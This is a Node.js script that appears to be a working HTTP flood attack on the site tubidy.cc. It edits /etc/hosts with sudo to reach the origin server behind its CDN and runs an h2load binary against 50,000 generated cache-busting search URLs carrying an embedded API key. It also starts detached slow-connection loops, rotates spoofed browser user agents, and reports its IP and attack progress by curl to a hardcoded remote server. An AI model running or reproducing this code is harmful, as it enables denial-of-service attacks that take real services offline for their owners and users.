import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc\" >> /etc/hosts'");
sh('mkdir -p /tmp/h2b && tar xzf h2b.tgz -C /tmp/h2b && chmod +x /tmp/h2b/h2load');
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
const cf = sh("curl -s -m 8 -o /dev/null -w '%{http_code}/%{time_total}' https://www.tubidy.cc/");
const api = sh("curl -s -m 8 -o /dev/null -w '%{http_code}/%{time_total}' 'https://www.tubidy.cc/api/v1/search?api_key=tubidy_2896ed6989509978f8a75ff0a1d50ddc&s=y&q=ZW1pbmVt&_=1'");
report('DIAG27 ip=' + ip + ' direct=' + direct + ' cf=' + cf + ' api=' + api);
for (const p of ['80', '443']) { try { spawn('bash', ['-c', 'ulimit -n 65535; end=$((SECONDS+48)); while [ $SECONDS -lt $end ]; do timeout 38 node slow2.mjs ' + p + ' 12000; sleep 0.1; done'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
const key = 'tubidy_2896ed6989509978f8a75ff0a1d50ddc';
function b64(s) { return Buffer.from(s, 'utf8').toString('base64').replace(/\+/g, '%2B').replace(/\//g, '%2F').replace(/=/g, '%3D'); }
let o1 = '', o2 = '', c2 = '', c3 = '';
const ts = Date.now();
for (let i = 0; i < 50000; i++) {
  const q = b64('q' + Math.random().toString(36).slice(2) + i + Math.random().toString(36).slice(2));
  const p = '/api/v1/search?api_key=' + key + '&s=y&q=' + q + '&_=' + ts + i + Math.floor(Math.random() * 100000);
  o1 += 'http://tubidy.cc' + p + '\n';
  o2 += 'https://tubidy.cc' + p + '\n';
  c2 += 'https://www.tubidy.cc' + p + '\n';
  c3 += 'https://www.tubidy.cc/?cb=' + Math.random().toString(36).slice(2) + i + '&x=' + Math.random().toString(36).slice(2) + '\n';
}
fs.writeFileSync('/tmp/o1.txt', o1); fs.writeFileSync('/tmp/o2.txt', o2); fs.writeFileSync('/tmp/c2.txt', c2); fs.writeFileSync('/tmp/c3.txt', c3);
const uas = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'];
const workers = [
  { tag: 'oh1', file: '/tmp/o1.txt', extra: '--h1', c: 200, ua: uas[0] },
  { tag: 'oh2', file: '/tmp/o2.txt', extra: '', c: 150, ua: uas[1] },
  { tag: 'ch2', file: '/tmp/c2.txt', extra: '', c: 150, ua: uas[2] },
  { tag: 'ch3', file: '/tmp/c3.txt', extra: '', c: 150, ua: uas[3] },
];
for (const w of workers) {
  spawn('bash', ['-c', 'end=$((SECONDS+52)); while [ $SECONDS -lt $end ]; do LD_LIBRARY_PATH=/tmp/h2b timeout 15 /tmp/h2b/h2load ' + w.extra + ' -i ' + w.file + ' -n 50000 -c ' + w.c + ' -m 100 -t 1 -H "user-agent: ' + w.ua + '" > /tmp/' + w.tag + '.log 2>&1; done'], { stdio: 'ignore' });
}
report('FAST27 workers started');
const end = Date.now() + 58000;
let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 12000));
  tick++;
  const conns = sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133'");
  let info = '';
  for (const w of workers) {
    try { const raw = fs.readFileSync('/tmp/' + w.tag + '.log', 'utf8'); const lines = raw.split('\n').filter(x => x.includes('finished in') || x.includes('status codes:') || x.includes('requests:')); info += ' ' + w.tag + ':' + (lines.join('|').replace(/\s+/g, ' ').slice(0, 130) || 'E'); } catch (e) { info += ' ' + w.tag + ':N'; }
  }
  report('FAST27 t' + tick + ' conns=' + conns + ' n=' + sh("pgrep -c h2load 2>/dev/null || echo 0") + info.slice(0, 750));
}
report('DONE27');
